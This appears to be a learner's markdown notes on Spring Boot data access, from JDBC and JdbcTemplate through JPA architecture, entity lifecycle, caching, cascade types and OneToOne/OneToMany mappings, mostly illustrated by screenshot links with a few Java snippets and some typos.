# <center><u>Spring Boot JPA:</u><center>

### <u>Before going to JPA , lets rec all JDBC </u>
JDBC(Java Database Connectivity) provides an interface to :
* Make connection with DB
* Query DB
* and process the result

Actual implementation is provided by Specific DB Drivers.
For Example :
* MYSQL
    * Driver : Connector/J
    * Class :com.mysql.cj.jdbc.Driver
* PostgreSQL
    * Driver :PostgreSQL JDBC Driver
    * Class :org.postgresql.Driver
* H2(in-memory)
    * Driver :H2 Database Engine
    * Class :org.h2.Driver

### <u>Using JDBC without SpringBoot</u>
![Screenshot 2025-08-25 211826.png](images/Screenshot%202025-08-25%20211826.png)

* We create one public class "DatabaseConnection" and one public method "getConnection()" and it is returning the "Connection" Objet , The first in geting connection is to load the driver "org.h2.Driver" in JVM.
* Then after we establish the connection and pass the url ,user,system admin.
* Then after handle the exception.

![Screenshot 2025-08-25 212756-imageonline.co-merged.png](images/Screenshot%202025-08-25%20212756-imageonline.co-merged.png)
* Another class we create is UserDAO.

* Connect to DB → Uses DatabaseConnection.getConnection().

* Run SQL Queries → Create table, insert users, or fetch users.

* Use Prepared Statements → Avoids SQL injection and sets values safely.

* Handle Exceptions → Wrapped in try-catch for SQLException.

* Clean Up → Always close connection/resources in finally block.

If we see above example:
* Connection
* Statement
* PrepareStatement
* ResultSet etc.

All are interfaces which JDBC provide and each specific driver provide the implementation for it.

But there are so much of BOILERCODE present like:
* Drive class loading
* DB Connection Making
* Exception Handing
* Closing of the DB connection and other objets like statement etc.
* Manual handling of DB Connection Pool.

### <u>Using JDBC with SpringBoot</u>
Fist we have to add this dependency in pom.xml.
![Screenshot 2025-08-25 213704.png](images/Screenshot%202025-08-25%20213704.png)

First dependency is for jdbc interface and all other things,and second dependency is for h2 database.

Springboot provide JDBCTemplete class ,which helps to remove all the boiler code.

![Screenshot 2025-08-25 214702.png](images/Screenshot%202025-08-25%20214702.png)
Here we create one basic POJO(class) User and here we declare userId,userName and age and getter and setter.

![Screenshot 2025-08-25 215127.png](images/Screenshot%202025-08-25%20215127.png)
* And now second we create UserRepository class .

1. @Repository

* This tells Spring that this class (UserRepository) is used for database work (like saving, updating, fetching data).

* 2.@Autowired JdbcTemplate jdbcTemplate;

* JdbcTemplate is a helper given by Spring to easily run SQL queries.

* @Autowired means Spring will automatically give us an object of JdbcTemplate.

3. createTable()
   ````java
       jdbcTemplate.execute("CREATE TABLE users ...");
   ````
    * This method creates a new table in the database called users with columns:

    * user_id → auto number (Primary Key)

    * user_name → text

    * age → number

4. insertUser(String name, int age)
````java
String insertQuery = "INSERT INTO users (user_name, age) VALUES (?, ?)";
jdbcTemplate.update(insertQuery, name, age);
````
* This method adds a new user into the table.
* ? are placeholders, and actual values (name, age) are inserted at runtime.

5. getUser():

 ```java
       String selectQuery = "SELECT * FROM users";
       return jdbcTemplate.query(selectQuery, (rs, rowNum) -> {
       User user = new User();
       user.setUserId(rs.getInt("user_id"));
       user.setUserName(rs.getString("user_name"));
       user.setAge(rs.getInt("age"));
       return user;
});
 ```


* This method fetches all users from the table.

* For each row from DB:

* Creates a User object.

* Fills it with id, name, and age.

* Returns the list of User objects.


![Screenshot 2025-08-25 220505.png](images/Screenshot%202025-08-25%20220505.png)

1. @Component

* Marks this class as a Spring-managed bean (so Spring can create and use it).

2. @Autowired UserRepository userRepository;

* This means Spring will inject (give) the UserRepository object here.

* So, this service can call repository methods without creating objects manually.

3. createTable()

````java
userRepository.createTable();
````

* Calls repository method to create users table in the database.

4. insertUser(String userName, int age)
```java
userRepository.insertUser(userName, age);

```

* Passes data (name & age) to repository to insert a new user into DB.

5. getUsers()
```java
List<User> users = userRepository.getUsers();
for(User user : users) {
System.out.println(user.userId + ":" + user.getUserName() + ":" + user.getAge());
}
return users;
```


* Fetches all users from the repository.

* Loops through them and prints details (id:name:age).

* Returns the list of users


![Screenshot 2025-08-25 221331.png](images/Screenshot%202025-08-25%20221331.png)

This application.properties provide the url,driver-name,username,password etc.
This datasource object in spring boot have two things first is database connection and second is connection pooling.

**Driver class loading:**
JdbcTemplate load it at the time of appliction startup in DriverManager class.

**DB Connection Making:**
JdbcTemplate takes care of it ,whenever we execute any query.

**Exception Handing:**
In Plain JDBC , we get abstract 'SQLException' but in jdbcTemplate ,we get error like DuplicateKeyException .

**Closing of the DB connection and other resources:**
When we invoke update or query method ,after success or failure of the operation ,jdbcTemplate takes care of either closing or return the connection to pool itself.

**Manual handling of DB Connection Pool:**
Spring boot provides default jdbc connection pool "HikariCp" with min and max pool size And we can change the configuration in application.properties.

![Screenshot 2025-08-25 222801.png](images/Screenshot%202025-08-25%20222801.png)


### JdbcTemplate have some methods :
![Screenshot 2025-08-25 223349-imageonline.co-merged.png](images/Screenshot%202025-08-25%20223349-imageonline.co-merged.png)


## ORM (Object Relational Mapping):
![Screenshot 2025-08-25 223833.png](images/Screenshot%202025-08-25%20223833.png)

* Acts as a bridge between Java Object and Database tables.
* Unlike JDBC , where we have to work with SQL,with this we can interact with database using java objects.

![Screenshot 2025-08-26 005137.png](images/Screenshot%202025-08-26%20005137.png)
First we have to add dependency when we add this JPA dependency this adds bring the Hibernate dependency also.

![Screenshot 2025-08-26 005147.png](images/Screenshot%202025-08-26%20005147.png)
Second We need to provide database connection required information like database ulr , driver name,username,password etc.

![Screenshot 2025-08-26 005935.png](images/Screenshot%202025-08-26%20005935.png)
* Third one need to create Entity , Entity means a java class which equivalent to a table in DB so the table is UserDetails and the table coloums are id , name , email.aAnd id is considered @Id as primary key and will be autogenerated .
* Whenever we create new instance of userDetails means we are creating a row in a table userDetails.


![Screenshot 2025-08-26 010759.png](images/Screenshot%202025-08-26%20010759.png)
* Fourth one is @Repository where the UserDetailsRepository is a interface which extends JpaRepository<UserDetails,Long> .
* JpaRepository provide interface and expose APIs to insert ,get , modify etc.
* For each entity we create a separate repository class.
* This separate class to write our own queries.

![Screenshot 2025-08-26 011441.png](images/Screenshot%202025-08-26%20011441.png)
![Screenshot 2025-08-26 013731.png](images/Screenshot%202025-08-26%20013731.png)
* Here we create one UserController class and have one api "/test-jpa" so when we hit it from postman wwe will control here .
* And inside this we first saveUser,so we have created one UserDetailsService class because controller call to service and service talk to repository .
* So we create service call and in service we have two methods saveUser() and getAllUser().
* So from controller when i am calling saverUser() it is calling SaveUser() and this is calling UserDetailRepository.save() and this repository already have methods by which it performs operation.
* then after we will call getAllUser() to fetch all the users and it invokes findAll() method and findAll also present in repository.
* if we have any other query which is not present in jpaRepository then we can write it in userDetailsRepository.

**To enable the console , we can add ,below two properties in "application.properties"**

spring.h2.console.enable=true
spring.h2.console.path=/h2-console

After adding these both properties we need to write this "http://localhost:8080/h2-console" in any browser then after our console will open and we the after we can see oue table and results.
![Screenshot 2025-08-26 014440.png](images/Screenshot%202025-08-26%20014440.png)

### JPA Architecture:
![Screenshot 2025-08-26 014934.png](images/Screenshot%202025-08-26%20014934.png)

1. Persistence Unit

    * Defined in persistence.xml.

    * It contains all configuration:

    * Database connection details (URL, username, password)

    * JPA provider (Hibernate, EclipseLink, etc.)

    * List of entity classes.

    * Role: It tells JPA which database to connect to and what entities to manage.

2. EntityManagerFactory

    * Created using the Persistence Unit.

    * Factory object: Used to create EntityManager objects.

    * Scope: Heavy object → Usually one per application.

    * Role: Manages the lifecycle of EntityManager.

3. EntityManager

    * Created from EntityManagerFactory.

    * Responsible for CRUD operations on entities.

    * Manages the interaction between Java Objects and the Persistence Context.

    * We use it like:

   ```java
      EntityManager em = entityManagerFactory.createEntityManager();
    ```
4. Persistence Context

    * A cache where JPA keeps track of entities during a transaction.

    * When we fetch an entity, it first checks here before going to the DB.

    * One Persistence Context per EntityManager.

    * Benefits: Provides dirty checking (automatic updates), transaction scope.

5. Entities

    * Java classes annotated with @Entity.

    * Represent database tables.

    * Example:
       ```java
        @Entity
        class Student {
          @Id
          private Long id;
          private String name;
   }
     ```      

6. JQL (Java Persistence Query Language)

    * Object-oriented query language similar to SQL but works on entities.

    * Example:

        ```java
          SELECT s FROM Student s WHERE s.name = 'John'
        ```
7. Dialect

    * Converts JQL to SQL specific to your database (MySQL, Oracle, PostgreSQL, etc.).

8. JDBC Driver

    * Responsible for actual database communication using SQL.

    * Converts SQL queries into database-specific protocol and fetches results.

9. Database (DB)

    * The actual relational database (e.g., MySQL, PostgreSQL) where data is stored.


**Relationships in the Diagram**

* Persistence Unit → EntityManagerFactory: 1:1 (One persistence unit creates one factory)

* EntityManagerFactory → EntityManager: 1:Many (Factory creates many managers)

* EntityManager → Persistence Context: 1:1

* Persistence Context → Entities: 1:Many (One context manages many entities)



**How the Flow Works**

1. Application Starts:

    * Reads persistence.xml → Creates Persistence Unit.

    * Creates EntityManagerFactory.

2. When You Need DB Operations:

    * Get EntityManager from the factory.

3. EntityManager Creates Persistence Context:

    * Tracks all entities during the transaction.

4. We Perform Operations:

    * em.persist(entity) → Adds to context.

    * On commit → JPA converts changes into SQL.

5. JQL → Dialect → SQL:

    * Query written in JQL is translated to SQL using the Dialect.

6. JDBC Driver Executes SQL:

    * Sends SQL to the database and returns results.

### Life cycle of Entity in Persistence Context:
![Screenshot 2025-08-26 024713.png](images/Screenshot%202025-08-26%20024713.png)

**What is Entity Life Cycle in JPA?**

In JPA, an entity (a Java object mapped to a DB table) goes through different states during its existence. These states are managed by the EntityManager and the Persistence Context.

1. New (Transient)

* What it means:
    * You just created the object using new, but it is not saved in the database yet and JPA is not tracking it.

* Example:

   ```java
    User user = new User();  // new object
   ```

* Important:
    * If you change it now, the database knows nothing about it.

2. Managed (Persistent)

    * What it means:
        * Now JPA knows about the object and is tracking it inside Persistence Context.
        * Any change you make will automatically be saved in the database when you commit.

    * How to get here?

        * Call persist(entity)

        * Or fetch from DB using find()

    * Example:
        ```java
        entityManager.persist(user); // Now Managed
        user.setName("John"); // This will go to DB when we commit
         ```


3. Detached

    * What it means:
        * The object was Managed before, but now JPA is not tracking it anymore.
        * If you change it now, the DB will NOT update.

    * How does it happen?

        * When EntityManager is closed

        * Or when you call detach(entity)

    * Example:
       ```java
      entityManager.detach(user);  // Now detached
      user.setName("Changed"); // DB will not know this 
      ```

    * How to make it Managed again?

        * Call merge(entity)



4. Removed

    * What it means:
        * The object is marked for deletion from the database.

    * How does it happen?

        * Call remove(entity) on a Managed object

    * When is it actually deleted?

        * When we call flush() or commit the transaction.

    * Example:
       ```java
       entityManager.remove(user); // Will be deleted on commit 
      ```



**Important Actions**

* persist(entity) → Saves a new object to DB (Transient → Managed)

* remove(entity) → Deletes object from DB (Managed → Removed)

* detach(entity) → Stops tracking the object (Managed → Detached)

* merge(entity) → Brings a detached object back to Managed state

* flush() → Syncs changes from memory to DB

* find() → Loads object from DB (Managed state)


**Role of Database**

* JPA does not write immediately.

* It writes to DB only on:

    * flush()

    * or transaction commit.

### First Level  Caching in JPA 

**What is Cache?**

A cache is like a short-term memory for your application.
It stores data temporarily so the app can get it quickly, without asking the database again and again.


**What is Caching?**

Caching is the process of saving data in that short-term memory (cache) so that next time, if the same data is needed, it can be fetched faster instead of going to the database.

**What is First-Level Caching in JPA?**

  *  Definition:
        * First-level cache is the default caching mechanism in JPA and Hibernate, provided by the Persistence Context (EntityManager).
        * It stores entities that are loaded or persisted during a transaction.

  * Scope:
        * Per Persistence Context (or per Hibernate Session).
        * Each EntityManager has its own cache.
        * Enabled by default and cannot be disabled.

  * Life:
        * Exists until the EntityManager is closed or the transaction ends.



**How It Works? **

1. When you query an entity using EntityManager or JPA Repository, JPA first checks the First-Level Cache (Persistence Context).

2. If the entity is found in the cache, it is returned immediately without hitting the database.

3. If the entity is not found, JPA executes the SQL query, fetches the entity from the database, and stores it in the cache.

4. Any further access to the same entity within the same Persistence Context returns the cached entity, not a new one.


**Example**
![Screenshot 2025-08-27 174829.png](images/Screenshot%202025-08-27%20174829.png)
![Screenshot 2025-08-27 174842.png](images/Screenshot%202025-08-27%20174842.png)
![Screenshot 2025-08-27 174927.png](images/Screenshot%202025-08-27%20174927.png)
![Screenshot 2025-08-27 174936.png](images/Screenshot%202025-08-27%20174936.png)
![Screenshot 2025-08-27 175014.png](images/Screenshot%202025-08-27%20175014.png)
![Screenshot 2025-08-27 175023.png](images/Screenshot%202025-08-27%20175023.png)
![Screenshot 2025-08-27 175030.png](images/Screenshot%202025-08-27%20175030.png)


**Detailed Working**

Step 1: Transaction Starts
* The method is annotated with @Transactional.
* Spring opens a transaction and creates a Persistence Context (EntityManager session).
* First-Level Cache is created automatically inside Persistence Context.

Step 2: First Fetch
```java
Student s1 = entityManager.find(Student.class, 1L);

```
* JPA checks the First-Level Cache inside the Persistence Context:

* Is Student with ID=1 present in cache? → NO (cache is empty now).

* So, JPA fires SQL query to the database:

````java
select * from student where id=1;

````

* JPA converts the database row into a Student object and stores it in the cache.

* Returns the Student object to s1.

Step 3: Second Fetch
````java
Student s2 = entityManager.find(Student.class, 1L);

````

* JPA again checks the First-Level Cache:

* Is Student with ID=1 present? → YES.

* JPA does NOT hit the database again.

* It returns the same object instance from the cache.

* So, s1 and s2 point to the same object in memory.

Step 4: Object Identity

```java
System.out.println(s1 == s2); // true
```

* Both references point to the same object because JPA manages it in the cache.

Step 5: Update in Cache
````java
s1.setName("Updated Name");
System.out.println(s2.getName());
````


* We updated s1, but s2 reflects the change too.

* Why? Because both are same object from cache, not separate copies.

Step 6: Commit Transaction

* When the transaction ends, JPA will flush changes from the cache to the database.

* Then it clears the First-Level Cache (Persistence Context is closed).



### Second Level Caching :
From the first level caching we already know that for each HTTP REQUEST different  Entity Manager object (session) are created, and its have it own persistence context(1st level cache).
 
![Screenshot 2025-08-27 185634.png](images/Screenshot%202025-08-27%20185634.png)

In Second Level Caching we will achieve it like this :

![Screenshot 2025-08-27 185855.png](images/Screenshot%202025-08-27%20185855.png)

Whenever any calls comes Entity Manager object created and each have its own persistence context , before it looks for DB it checks another layer which is second level layer .
Even if we are hitting different request then have each thing is different but the second layer caching is common and all shares L2 Sharing (second layer sharing).When the data comes from the data it first first come in L2 second then after in first layer caching then after in entity manger object and so on.

* For second level caching first we have add these dependencies :

![Screenshot 2025-08-27 191223.png](images/Screenshot%202025-08-27%20191223.png)

* then application.properties :
![Screenshot 2025-08-27 191838.png](images/Screenshot%202025-08-27%20191838.png)

* then after Entity class :
![Screenshot 2025-08-27 192021.png](images/Screenshot%202025-08-27%20192021.png)

   * There are four types of strategy :
     1. READ_ONLY :
       * Good for static data which do not require any updates.
       
       * If try to update just entity,exception will come.
     
     2.  READ_WRITE :
       * During read, it put shared lock , other Read can also acquire shared lock but no write opration.
       * During update,it put exclusive lock , other read and write operation not allowed.
       ![Screenshot 2025-08-27 193021.png](images/Screenshot%202025-08-27%20193021.png)
      
     3. NOTSTRICT_READ_WRITE :
       * During read, no lock is acquired at all.
       * During Update ,after txn commit successful , Cache is mark invalidation not any updated with fresh data.
       * Good for heavy read application.
       * So if update and read happens in parallel, is a chance hat read operation get the stale data.
     
     4.  TRANSACTIONAL :
       * Acquire read and write lock.
       * Updates the cache too after txn commit successfully.
       * Any other read operation during cache lock,goes directly to DB.
       * Any other write operation during cache lock,waits in queue.
   


## Map DTO to Table using JPA annotations:

**spring.jpa.hibernate.ddl-auto** configuration tells hibernate regarding how to create and manage the DB schema.
![Screenshot 2025-08-28 201733.png](images/Screenshot%202025-08-28%20201733.png)

* What is DTO vs Entity?

   * Entity → Represents a database table (persistent object).

   * DTO (Data Transfer Object) → Used to transfer data between layers (Controller → Service → Client).

   * Sometimes people combine them (map DTO directly to table), but best practice is keeping them separate.

* Example  (UserDTO as Entity)
````java
import jakarta.persistence.*;

@Entity
@Table(name = "users")
public class UserDTO {

    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    @Column(name = "username", nullable = false, unique = true, length = 50)
    private String username;

    @Column(name = "email", nullable = false, unique = true, length = 100)
    private String email;

    @Column(name = "password", nullable = false)
    private String password;

    public UserDTO() {} // default constructor

    public UserDTO(String username, String email, String password) {
        this.username = username;
        this.email = email;
        this.password = password;
    }

    // Getters and Setters
    public Long getId() { return id; }
    public void setId(Long id) { this.id = id; }

    public String getUsername() { return username; }
    public void setUsername(String username) { this.username = username; }

    public String getEmail() { return email; }
    public void setEmail(String email) { this.email = email; }

    public String getPassword() { return password; }
    public void setPassword(String password) { this.password = password; }
}
````

* Explanation  ;
1. import jakarta.persistence.*;

   * This imports all JPA annotations (like @Entity, @Table, @Id).

   * Without this, you cannot tell JPA how to map class → table.

2. @Entity

   * Declares this class as a JPA entity.

   * Means: JPA will map this class to a database table automatically.

   * Without this, Hibernate will not manage this class.

3. @Table(name = "users")

   * Defines which table this entity maps to.

   * name = "users" → the table name in the database is users.

   * If you don’t specify, JPA will use the class name (UserDTO) as table name.

4. @Id

   * Marks the primary key of the table.

   * Every entity must have one @Id field, otherwise JPA won’t work.

5. @GeneratedValue(strategy = GenerationType.IDENTITY)

   * Tells JPA how to generate IDs automatically.

   * GenerationType.IDENTITY → Auto-increment column in DB (MySQL, PostgreSQL).

   * Other strategies:

      * AUTO → Hibernate decides.

      * SEQUENCE → Uses sequence objects (Oracle/Postgres).

      * TABLE → Uses a table to generate IDs.

6. private Long id;

   * This is the primary key column.

   * Type can be Long, Integer, UUID, etc.

7. @Column

   * Defines how each Java field maps to a table column.

Example:
```java
@Column(name = "username", nullable = false, unique = true, length = 50)
private String username;
```


   * name = "username" → column name in DB.

   * nullable = false → cannot be NULL.

   * unique = true → must be unique (no duplicates).

   * length = 50 → max 50 characters.


8. Constructors
   ```java
   public UserDTO() {}   // Default Constructor
   public UserDTO(String username, String email, String password) { ... }
    ```


   * JPA needs a default (no-args) constructor to create objects when fetching from DB.

   * Parameterized constructors help you easily create objects.

9. Getters and Setters
  ```java
 public String getUsername() { return username; }
public void setUsername(String username) { this.username = username; }. 
```

   *  JPA uses getters & setters to read/write fields.

**Repository Layer**

````java
import org.springframework.data.jpa.repository.JpaRepository;

public interface UserRepository extends JpaRepository<UserDTO, Long> {
UserDTO findByUsername(String username);
}
````


* JpaRepository<UserDTO, Long> → generic repository.

   * UserDTO → Entity class.

   * Long → Type of primary key.

* Provides methods like:

   * save(), findById(), findAll(), deleteById().

* Custom method → findByUsername(String username) → JPA automatically creates SQL:

  ````java
   SELECT * FROM users WHERE username = ?;
  ````



## <u>@OneToOne Mapping Unidirection and Bidirectional</u>

### @OneToOne Unidirectional :
  * One Entity(A) references only one instance of another Entity(B).
  * But reference to exist only in one direction because from parent(A) to child(B).
  * For Example one User can have only one Address so here  User can  have a reference to Address, and it is on one side that User can get Address details but from Address we can't get User details.
   
    ![Screenshot 2025-08-27 210519.png](images/Screenshot%202025-08-27%20210519.png)
     
   Here we have one entity with table name **UserDetails** it has certain details like id,name,phone and also have a reference of userAddress(another entity) like a foreign key  that way we use @OneToOne(cascade=CascadeType.ALL) annotation .
   @OneToOne  creates a foreign key  in UserDetails .
   And in another side we have entity UserAddress which have  street,city,state,country,pincode,and some unique id as primary key and autoincrement .
   So the tables will be look like this :
   ![Screenshot 2025-08-27 225811.png](images/Screenshot%202025-08-27%20225811.png)
   
  * By default hibernate choose:
     * The Foreign Key(FK) name as:<field_name_id>
        that's why for"userAddress" it created the FK name as :user_address_id
     * Chooses the Primary Key(PK) of other table .
    But if we need more control over it , we can use @JoinColumn annotation,with the help of this we can define about foreign key what will be is show and what will be the name.
     ![Screenshot 2025-08-27 230929.png](images/Screenshot%202025-08-27%20230929.png)
     ![Screenshot 2025-08-27 231057.png](images/Screenshot%202025-08-27%20231057.png)

    what about composite key , how to reference it?
     we need to use @JoinColumns and need to map all the columns.
   
  ![Screenshot 2025-08-27 231543.png](images/Screenshot%202025-08-27%20231543.png)
   ![Screenshot 2025-08-27 231613.png](images/Screenshot%202025-08-27%20231613.png)
   Here we want to create 1:1 unidirection mapping , we have another entity UserDetails it has certain own fields like primary key id , name , phone . Now we want to create a foreign key that can be reference the UserAddress entity , for this we define a field userAddress and annotated with @OneToOne and also use @JoinColumns ,in the case of composite key we have to provide all the composites id here which are existing at UserAddressCK class 
   the tables will be looking like this:
   ![Screenshot 2025-08-27 232802.png](images/Screenshot%202025-08-27%20232802.png)
  
 <u>Now before we proceed with further mappings , there is one more important things is :</u> 
 ![Screenshot 2025-08-27 233437.png](images/Screenshot%202025-08-27%20233437.png) 
   * Without CascadeType ,any operation on the parent do not affect child entity.
   * Managing Child entities explicitly can be erring. 
    
   **CascadeType.PERSIST**
   * Persisting/Inserting the User entity automatically persists its associated UserAddress entity data.
    ![Screenshot 2025-08-27 234639.png](images/Screenshot%202025-08-27%20234639.png)
     we have a UserDetails and it has some fields and also have a foreign key with address_id as name and id as referencedColumn.
    ![Screenshot 2025-08-27 235328.png](images/Screenshot%202025-08-27%20235328.png)
     ![Screenshot 2025-08-27 235438.png](images/Screenshot%202025-08-27%20235438.png)
       Here one controller class of the UserDetails and we are inserting saveUser so this is off UserDetailService and, it again calls to repository.
       
      Now here are calling  this post api and passing this body so in this body it is accepting UserDetails so it provide like name ,phone , state , street etc. when we invoke this it call save(User) and response is below :
     ![Screenshot 2025-08-28 000526.png](images/Screenshot%202025-08-28%20000526.png)
      ![Screenshot 2025-08-28 001319.png](images/Screenshot%202025-08-28%20001319.png)
       here the id is in both UserDetails and UserAddress . 
      ![Screenshot 2025-08-28 001616.png](images/Screenshot%202025-08-28%20001616.png)

**CascadeType.PERSIST**
   *Updating the User entity automatically updates its associated UserAddress entity data.
     
   Lets first see , what happen if we use only PERSIt Cascade type then:
   ![Screenshot 2025-08-28 003736.png](images/Screenshot%202025-08-28%20003736.png)
   ![Screenshot 2025-08-28 004147.png](images/Screenshot%202025-08-28%20004147.png)
   This is the controller class which have @PostMapping and @PutMapping so here the UpdateUser() will call the updateUser() of service ,this updateUser() update this User with new user .
   we are using same "save" method to update internally it checks , if its new entity or not , by looking for ID field present in entity object.Since we are passing ID in Request Body,it will try to update instead of insert.
   ![Screenshot 2025-08-28 005407.png](images/Screenshot%202025-08-28%20005407.png)
   First is insert operation we provide user and userAddress details .
   Second is update operation here we hit put api and try to update user one , we also put the id in both but as we can see that we change the city from Bangalore to Bengaluru but here the name is properly updated but not city ,it is same as before because of PERSIT for the update we need to use MERGE. 
  
   ![Screenshot 2025-08-28 010346.png](images/Screenshot%202025-08-28%20010346.png)
   
  ![Screenshot 2025-08-28 010242.png](images/Screenshot%202025-08-28%20010242.png)
   
  Here we want insert and update both so we use PERSIT and MERGE both . and the updation is also get successfully done

  ![Screenshot 2025-08-28 010821.png](images/Screenshot%202025-08-28%20010821.png)

**CascadeType.REMOVE**
* Deleting the user entity automatically delete its associated UserAddress entity data.
  ![Screenshot 2025-08-28 011248.png](images/Screenshot%202025-08-28%20011248.png)
   hit the delete api then the deleteUser() method invoke and find the id and call the another deletedUser() method of service and then it again call the deleteById() method .
  ![Screenshot 2025-08-28 011705.png](images/Screenshot%202025-08-28%20011705.png)
 
 ![Screenshot 2025-08-28 011752.png](images/Screenshot%202025-08-28%20011752.png)
 we create UserDetails entity and take the cascade type REMOVE WITH MEREGE AND PERSIST and also a foreign key address_id.
 
 so we first perform insert with these properties :
 ![Screenshot 2025-08-28 012119.png](images/Screenshot%202025-08-28%20012119.png)
 after this delete operation 
 ![Screenshot 2025-08-28 012322.png](images/Screenshot%202025-08-28%20012322.png)

**CascadeType.REFRESH and CascadeType.DETACH**
* Both are less frequently used.



**<u>We saw insert,update,remove operation but what about get ?</u> **
  Does child entities always get loaded with Parent Entity?
  yes and loading also have two types:
   1. Eager Loading :
      * It means ,associated entity is loaded immediately with the parent entity.
      * Default for @OneToOne and @ManyToOne.
      ![Screenshot 2025-08-28 015438.png](images/Screenshot%202025-08-28%20015438.png)
      ![Screenshot 2025-08-28 015451.png](images/Screenshot%202025-08-28%20015451.png)

      * JPA ,do an assumption that ,since there is only 1 child entity present , so possibly it might be required while accessing parent entity.

   2.Lazy Loading    
   * It means , associated entity is NOT loaded immediately.
   * Only loaded when explicitly accessed like when we call userDetail.getUserAddress().
   * Default for @OneToMany , @ManyToMany.
    ![Screenshot 2025-08-28 021004.png](images/Screenshot%202025-08-28%20021004.png)
    ![Screenshot 2025-08-28 020953.png](images/Screenshot%202025-08-28%20020953.png)
   * But here ,there can be many child entities present for a parent entity,so returning all the rows of the child entity might impact performance , so by-default impact performance ,so by default it uses LAZY technique.

### @OneToOne Unidirectional :
* Both entities hold reference to each other,means:
   * UserDetails has a reference to UserAddress.
   * UserAddress also has a reference back to UserDetails (only in object ,not in DB table)
1. Owner side:
 * Holds the Foreign Key relationship in a table.
 ![Screenshot 2025-08-28 022534.png](images/Screenshot%202025-08-28%20022534.png)


2. Inverse side:
 * No foreign key is created in table 

  ![Screenshot 2025-08-28 022633.png](images/Screenshot%202025-08-28%20022633.png)
  
![Screenshot 2025-08-28 022933.png](images/Screenshot%202025-08-28%20022933.png)

  But we now have capability to go backward from UserAddress to UserDetails.
     Created  a controller and service class to query UserAddress entity.
   ![Screenshot 2025-08-28 023403.png](images/Screenshot%202025-08-28%20023403.png)
   ![Screenshot 2025-08-28 023436.png](images/Screenshot%202025-08-28%20023436.png)
   ![Screenshot 2025-08-28 023545.png](images/Screenshot%202025-08-28%20023545.png)
   ![Screenshot 2025-08-28 023632.png](images/Screenshot%202025-08-28%20023632.png)
   ![Screenshot 2025-08-28 023715.png](images/Screenshot%202025-08-28%20023715.png)
   ![Screenshot 2025-08-28 023910.png](images/Screenshot%202025-08-28%20023910.png)
   ![Screenshot 2025-08-28 024117.png](images/Screenshot%202025-08-28%20024117.png)
    
   Why Because:
   During response construction:
   1. Jackson Starts serializing UserAddress after UserAddress is serialized.
   2. It encounters UserDetails within UserAddress and starts serializing it.


Infinite Recursion issue in bidirectional mapping can solved via:

<u>@JsonManagedReferenced and @JsonBackReference</u>
1. @JsonManagedReferenced :
   * Should be used only in Owing entity.
   * Tells explicitly Jackson to go ahead and serialize the child entity.
   ![Screenshot 2025-08-28 025340.png](images/Screenshot%202025-08-28%20025340.png)


2. @JsonBackReference :
   * Should only be used with Inverse/Child entity.
   * Tells explicitly Jackson to not serialize the parent entity.
   ![Screenshot 2025-08-28 025546.png](images/Screenshot%202025-08-28%20025546.png)


### @OneToMany Unidirectional :
* One entity associated with multiple records in another entity
  like: User can have many Orders.

* Reference exist only in 1 direction i.e. from Parent to Child.

* Since its 1:Many, means 1 parent have multiple child and we can not store multiple
  child ids in 1 parent row, so it creates a NEW TABLE and stores the mapping.

* By default its Lazy loading, means when query parents, child rows are not fetched.
 ![Screenshot 2025-08-28 031020.png](images/Screenshot%202025-08-28%20031020.png)

Here we have UserDetails entity and some fields and in another side we create OrderDetails entity which have id and productName fields.
we have one to many mapping so we create and manage a foreign key and also define the cascade type .
If we perform any operation on parent it will be applied on child.
and tables and our tables  User_details and Order_details look like this:
 
![Screenshot 2025-08-28 031738.png](images/Screenshot%202025-08-28%20031738.png)
  
And now for the one to many table ,the new default table will be created which below:
![Screenshot 2025-08-28 032046.png](images/Screenshot%202025-08-28%20032046.png)

**What if we don't want to create new table:**
* We can use @JoinColumn ,this also tells JPA that we want to store the FK in child table instead of creating a new table.

![Screenshot 2025-08-28 032536.png](images/Screenshot%202025-08-28%20032536.png)

The tables look like this:
![Screenshot 2025-08-28 032824.png](images/Screenshot%202025-08-28%20032824.png)
![Screenshot 2025-08-28 033004.png](images/Screenshot%202025-08-28%20033004.png)
first we insert call means we call the user and with the details like name ,phone and list of orders we are giving two IceCream,ColdDrink . when we hit it the data inserted and user get user id and order also get ids like 1 and 2.

![Screenshot 2025-08-28 033109.png](images/Screenshot%202025-08-28%20033109.png)

Then after we do GET CALL (LAZY) .
![Screenshot 2025-08-28 090248.png](images/Screenshot%202025-08-28%20090248.png)
As we know one to many is by default lazy , in UserDetailsService call fetchUser() with id so first we find the user with id ,now we construct the DTO with fields id,name,phone and orders and printing one message "going to query order table here now"
![Screenshot 2025-08-28 090750.png](images/Screenshot%202025-08-28%20090750.png)
now we call GET and get the output :
![Screenshot 2025-08-28 091142.png](images/Screenshot%202025-08-28%20091142.png)


Now with one to many there is one question comes that our user have four order and in future we update it and take that user have three order and we are removing the order four from the collection and call save if we are not doing orphan removal then the fourth will be null means orphan .

**Orphan Removal:
Automatically removes child entry when child removed from parent collection.
![Screenshot 2025-08-28 092303.png](images/Screenshot%202025-08-28%20092303.png)
![Screenshot 2025-08-28 092812.png](images/Screenshot%202025-08-28%20092812.png)
 
After it call the get api 
![Screenshot 2025-08-28 093055.png](images/Screenshot%202025-08-28%20093055.png)
In console the output :
![Screenshot 2025-08-28 093224.png](images/Screenshot%202025-08-28%20093224.png)

Now if we use orphan removal :
![Screenshot 2025-08-28 093411.png](images/Screenshot%202025-08-28%20093411.png)
The same api we will hit and get the id 1's user is deleted.
![Screenshot 2025-08-28 093448.png](images/Screenshot%202025-08-28%20093448.png)


### @OneToMany Bidirectional :
* Parent reference to child.
* Each child reference to Parent.

1. Inverse Side:
* No foreign key is created in table.
* Only holds Object reference of owning entity.
![Screenshot 2025-08-28 094811.png](images/Screenshot%202025-08-28%20094811.png)
![Screenshot 2025-08-28 095447.png](images/Screenshot%202025-08-28%20095447.png)
2. Owning Side:
* Holds the foreign key relationship in a table. 
![Screenshot 2025-08-28 094646.png](images/Screenshot%202025-08-28%20094646.png)

![Screenshot 2025-08-28 095823.png](images/Screenshot%202025-08-28%20095823.png)
![Screenshot 2025-08-28 095843.png](images/Screenshot%202025-08-28%20095843.png)


### @ManyToOne Bidirectional :
* In this we generally talk from the perceptive of child like: Many orders can be of one user.
* So still ,user is considered as parent and order as child.
* parent don't have reference to child .
* Each child has reference to parent.
![Screenshot 2025-08-28 100455.png](images/Screenshot%202025-08-28%20100455.png)

### @ManyToMany Unidirectional :
* Reference from One way only.

